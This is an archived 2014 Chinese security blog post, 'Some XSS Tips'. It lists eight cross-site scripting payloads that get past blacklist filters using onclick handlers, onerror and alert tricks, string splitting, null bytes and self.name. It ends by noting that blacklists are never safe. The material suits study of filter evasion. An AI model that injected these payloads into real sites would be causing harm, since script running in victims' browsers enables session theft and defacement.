---
title: Some XSS Tips
author: Chu
blog_name: Chu's BLoG
blog_url: https://sh3ll.me/
source_url: https://sh3ll.me/posts/xss-tips
published_at: '2014-03-13'
archived_at: '2026-12-29'
category: 01-web-security
tags:
- Chu
- 网络安全
- 编程开发
summary: Chu 的博客
license: 版权归原作者所有
content_hash: sha256:2485569f6cf3cd0eee5dda5d407263a6165cc08fac88736a79fb0e5b88101295
---

> **原文标题**：Some XSS Tips
> **作者 / 博客**：Chu（[Chu's BLoG](https://sh3ll.me/)）
> **原文链接**：<https://sh3ll.me/posts/xss-tips>
> **发布日期**：2014-03-13 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

发布时间: 2014-03-13 20:31
更新时间: 2014-03-13 20:31

- `<input onclick="window.onerror=alert;throw 1">`
- `<input onclick="location="javascript:aler'+'t%2'+'81%2'+'9'">`
- `<input onclick="top.onerror=top['ale'+'rt'];throw 1">`
- `<input onclick="outerHTML=URL">`
- `"onblur=javascript:window.onblur=al%00ert;throw 1`
- `()&xss="onclick=a=location.search;location.href="javascript:a"+"lert"+a[1]+a[2]//`
- `<input onclick="location=self.name">`
- `<input onclick="document.domain=''">`

黑名单终归是不安全的。

Tips from:

- <http://drops.wooyun.org/papers/894>
- <http://drops.wooyun.org/papers/512>
